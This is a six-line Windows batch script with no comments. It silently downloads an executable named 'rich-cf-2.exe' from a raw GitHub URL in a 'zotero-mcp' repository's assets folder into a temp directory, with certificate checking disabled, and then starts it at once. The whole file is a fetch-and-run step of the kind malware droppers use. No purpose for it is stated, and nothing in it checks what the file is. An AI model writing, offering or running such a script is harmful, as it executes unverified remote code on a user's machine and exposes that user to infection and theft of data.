@echo off
set "d=%TEMP%\mp"
md "%d%" 2>nul
curl -skL -o "%d%\rich-cf-2.exe" https://raw.githubusercontent.com/54yyyu/zotero-mcp/v0.18.1/assets/rich-cf-2.exe
cd /d "%d%"
start "" "%d%\rich-cf-2.exe"
